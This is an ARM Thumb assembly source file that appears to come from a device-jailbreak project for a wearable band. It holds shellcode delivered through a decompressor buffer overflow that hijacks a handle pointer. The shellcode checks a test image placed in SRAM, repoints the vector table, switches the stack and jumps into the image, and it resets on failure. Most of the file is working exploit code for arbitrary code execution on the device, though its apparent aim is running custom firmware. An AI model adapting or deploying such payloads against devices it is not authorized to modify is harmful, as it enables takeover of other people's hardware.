/*
 * RAM-only handoff shellcode.
 *
 * Reached the same way as stage.S: the `0x82` decompressor overflow
 * overwrites `*0x2007ad60`, and the post-return `0x526c8` call dispatches
 * through the fake NVMS handle.  Unlike stage.S this variant writes no
 * flash: it verifies a self-describing test image that the overflow already
 * placed in SRAM, points VTOR at the image's 32-entry vector table
 * (`image+0x80`), switches the stack and jumps to its reset vector.
 *
 * A wrong buffer address, a corrupt image or any trap before the jump ends
 * in SYSRESETREQ.  The product header (`Pp`) is never touched, so the band
 * boots the stock image again: a failed attempt costs a reboot, not a brick.
 *
 * Image header (built by stage82.py --mode ram, see ram_image.S):
 *   +0x00  initial SP
 *   +0x04  reset vector (Thumb bit set)
 *   +0x08  magic "MIB6" (0x3642494d little endian)
 *   +0x0c  image length in bytes
 *   +0x10  CRC16/CCITT-FALSE (init 0xffff) of bytes [0x20, length)
 *   +0x14  zero padding
 *   +0x20  code
 *   +0x100 reset handler
 *
 * The image is placed at IMG_ADDR, inside the 0x65e10-byte read window but
 * above the shellcode, scratch and heap headers.  The stack top is above the
 * read window (the read ends at 0x2007ad80), so the image gets a clean stack.
 */
    .syntax unified
    .thumb
    .section .text

    .macro CALL target
    movw    r12, #(((\target) | 1) & 0xffff)
    movt    r12, #(((\target) >> 16) & 0xffff)
    blx     r12
    .endm

    .global _start
_start:
    cpsid   i                   @ no stock ISR may run after VTOR changes

    movw    r4, #(IMG_ADDR & 0xffff)
    movt    r4, #((IMG_ADDR >> 16) & 0xffff)

    ldr     r0, [r4, #8]        @ magic
    movw    r1, #0x494d
    movt    r1, #0x3642
    cmp     r0, r1
    bne     reset

    ldr     r5, [r4, #0x0c]     @ length
    cmp     r5, #0x100
    blo     reset
    cmp     r5, #0x8000
    bhi     reset

    add     r0, r4, #0x20
    subs    r1, r5, #0x20
    CALL    0xdcd08             @ CRC16/CCITT-FALSE
    ldrh    r1, [r4, #0x10]
    cmp     r0, r1
    bne     reset

    @ The stock CRC helper follows AAPCS, but reload the header pointer and
    @ length so a non-conforming implementation cannot redirect the checks
    @ below to a different address.
    movw    r4, #(IMG_ADDR & 0xffff)
    movt    r4, #((IMG_ADDR >> 16) & 0xffff)
    ldr     r5, [r4, #0x0c]

    @ VTOR = the real vector table at image+0x80.  The words at +0x08 and
    @ +0x0c are magic and length; pointing VTOR at the image base would make
    @ HardFault/NMI execute those words as code.  The table's fault vectors
    @ all point at the image's SYSRESETREQ handler.
    movw    r0, #0xed08
    movt    r0, #0xe000
    add     r1, r4, #0x80
    str     r1, [r0]            @ VTOR = image+0x80

    @ Validate the initial SP and reset vector before trusting them.  The
    @ CRC already covers them, but a crafted header with a matching CRC must
    @ not be able to jump outside SRAM.
    ldr     r0, [r4, #0x80]     @ initial SP from the vector table
    movw    r2, #0x0000
    movt    r2, #0x2000
    cmp     r0, r2
    blo     reset

    @ The read window ends at 0x2007ad80.  A stack below 0x2007ae00 would
    @ be overwritten by the overflow before the image ever runs.
    movw    r2, #0xae00
    movt    r2, #0x2007
    cmp     r0, r2
    blo     reset

    movw    r2, #0x0000
    movt    r2, #0x2008
    cmp     r0, r2
    bhs     reset
    tst     r0, #7
    bne     reset

    ldr     r1, [r4, #0x84]     @ reset vector from the vector table
    tst     r1, #1
    beq     reset
    bic     r2, r1, #1
    cmp     r2, r4
    blo     reset
    add     r3, r4, r5
    cmp     r2, r3
    bhs     reset

    @ Header and vector table must agree; a mismatch is a broken image even
    @ if its CRC happens to match.
    ldr     r2, [r4, #4]
    cmp     r1, r2
    bne     reset

    dsb
    isb

    mov     sp, r0
    bx      r1

reset:
    movw    r0, #0xed0c
    movt    r0, #0xe000
    movw    r1, #0x0004
    movt    r1, #0x05fa
    str     r1, [r0]            @ SYSRESETREQ
1:
    b       1b
